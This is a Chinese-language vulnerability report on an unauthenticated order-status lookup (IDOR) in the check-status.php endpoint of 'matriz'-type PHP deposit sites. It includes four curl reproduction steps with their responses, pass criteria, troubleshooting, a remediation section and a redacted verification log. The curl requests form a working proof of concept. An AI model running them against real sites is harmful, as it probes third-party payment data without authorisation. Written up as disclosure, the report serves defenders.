# matriz 系 PHP 充值站 /api/v1/check-status.php 未授权订单状态查询（IDOR）

## 1. 结论与影响面

`GET /api/v1/check-status.php?transacao_id=<ID>` 对请求方**不做任何会话/归属校验**：

- 匿名（无 Cookie、无 Authorization、无 token 头）可查；
- 携带任意第三方账号的 `token_user` 会话，结果与匿名完全一致；
- 响应即 `{"ok":true,"status":"PENDING"}` / `"PAID"` / `"NOT_FOUND"`，随订单 ID 真实变化。

泄露内容仅止于「该 PIX 单的支付状态」，不含金额、手机号、实名。`transacao_id` 形如
`MZ<uid>T<unix秒><16位hex>`，后缀是随机串（≈64 bit），**不可枚举**，因此定级 low。
实战价值：零凭据确认他人入金是否到账，可用于社工/诈骗受害链取证与资金面侦察的旁证。

## 2. 前置条件

- 目标为 matriz 系 PHP 充值/资金盘：入口页形如 `/home/register?id=<siteId>`，后端接口两套前缀
  `/api/v1/`（状态/公共）与 `/api/matriz/`（业务，如 deposit-create.php）。
- 已知道一个 `transacao_id`（格式见上）。来源：受害者充值页/前端轮询参数、分享的支付链接、
  前端日志或泄露渠道。
- 若要自己造一张单来验证：需要一个已注册会员会话（Cookie `token_user=<session>`）。
- **本机挂系统代理/fake-ip 时必须禁用**：`curl --noproxy '*'`，Python `requests(trust_env=False)`，
  否则会拿到代理页 / 假 200，属该类目标第一误判源。

## 3. 复现（四步）

变量：`HOST` 目标域名；`<B_SESSION>` 属主会话值；`<A_SESSION>` 非属主会话值。

### 步 1：属主 B 建一张真实 PIX 充值单，取得 transacao_id

```bash
curl -s --noproxy '*' -X POST "https://$HOST/api/matriz/deposit-create.php" \
  -H 'Content-Type: application/json' \
  -H 'Cookie: token_user=<B_SESSION>' \
  -H 'siteCode: <siteCode>' -H 'currency: BRL' -H 'x-version: 9' \
  -H 'platformType: 5' -H 'devicetype: 3' -H 'device: <uuid>' \
  -H 'x-data-mode: plain' \
  -H "Origin: https://$HOST" -H "Referer: https://$HOST/home/register?id=<siteId>" \
  -d '{"amount":322.84,"tracking":{}}'
```

期望 200：

```json
{"ok":true,
 "correlationID":"MZ<uid>T<unix><16hex>",
 "transacao_id":"MZ<uid>T<unix><16hex>",
 "amount":"322.84",
 "brCode":"000201...","paymentLink":"...","event_id":"ic_MZ..."}
```

只读侦察时不需要这一步；有 ID 即可直接跳到步 2。

### 步 2：匿名查询（本漏洞核心）

```bash
curl -s --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  "https://$HOST/api/v1/check-status.php?transacao_id=MZ<uid>T<unix><16hex>"
```

无任何 Cookie/Authorization/token 头。期望：

```json
{"ok":true,"status":"PENDING"}
```

### 步 3：非属主会话查询（证明无归属校验）

```bash
curl -s --noproxy '*' \
  -H 'Cookie: token_user=<A_SESSION>' \
  "https://$HOST/api/v1/check-status.php?transacao_id=MZ<uid>T<unix><16hex>"
```

期望与步 2 **完全一致**（同 status）。若此处变成 401/403 或 NOT_FOUND，说明该实例已补归属校验，
本条不成立。

### 步 4：阴性对照（证明不是固定回显）

```bash
# 4a 末位改一个字符 → 应 NOT_FOUND
curl -s --noproxy '*' "https://$HOST/api/v1/check-status.php?transacao_id=MZ<uid>T<unix><16heX改1位>"
# → {"ok":true,"status":"NOT_FOUND"}

# 4b 格式不符 → 参数解析报错，而非查询结果
curl -s --noproxy '*' "https://$HOST/api/v1/check-status.php?transacao_id=MZ1"
# → 400 {"ok":false,"error":"transacao_id ausente"}
```

## 4. 判据

四条全过才算成立：

1. 真实单在步 2 返回 200 且 `ok=true`、`status` ∈ {PENDING, PAID, EXPIRED...}（非 NOT_FOUND）；
2. 步 2 无任何凭据头；
3. 步 3 非属主会话结果与步 2 相同；
4. 步 4 阴性对照分别为 NOT_FOUND / 400 参数错误（排除 SPA 回落与固定回显）。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回 HTML/代理页、莫名其妙 200 | 走了系统代理或 fake-ip。加 `--noproxy '*'`，Python 用 `trust_env=False` |
| 400 `{"ok":false,"error":"transacao_id ausente"}` | 参数名或格式不对：必须 `transacao_id=` 且值为完整 `MZ<uid>T<unix><16hex>`；`MZ1`/空值会命中此分支 |
| 200 但 status=NOT_FOUND | ID 已失效/不存在，或后缀改错；先拿一个刚创建的单做基线 |
| 401/403 | 该实例已加鉴权（版本差异），或请求被前置 WAF 拦；对比步 2/3 的差异定位 |
| 建单 401/500（步 1） | 缺 `token_user`、缺 siteCode/currency/device 等站点头，或该租户关闭了自助注册；只做只读验证可跳过步 1 |

## 6. 修复方向（给防守方）

在 check-status.php 内：先解析 `token_user` 会话得到 uid，再校验 `transacao_id` 前缀中的 uid
与订单行的 `owner_uid` 一致（或直接以会话 uid 作为查询条件），匿名与跨用户请求一律 401/404；
不要把支付状态当作公开轮询资源。同时 `transacao_id` 后缀保持不可预测（现状已满足）。

## 7. 原始验证记录（脱敏）

```
B owner uid: <UID_B> amount: 322.84 status: 200
ORDER: {"ok": true, "correlationID": "MZ<UID_B>T<unix><16hex>", "transacao_id": "...", "amount": "322.84"}
ANON check-status of B's order -> 200 {"ok":true,"status":"PENDING"}
A    check-status of B's order -> 200 {"ok":true,"status":"PENDING"}
ANON check-status tampered id  -> 200 {"ok":true,"status":"NOT_FOUND"}
ANON check-status malformed     -> 400 {"ok":false,"error":"transacao_id ausente"}
另一复现：匿名查他人 uid=<UID_C> 的单 MZ<UID_C>T<unix><16hex> -> 200 {"ok":true,"status":"PENDING"}
```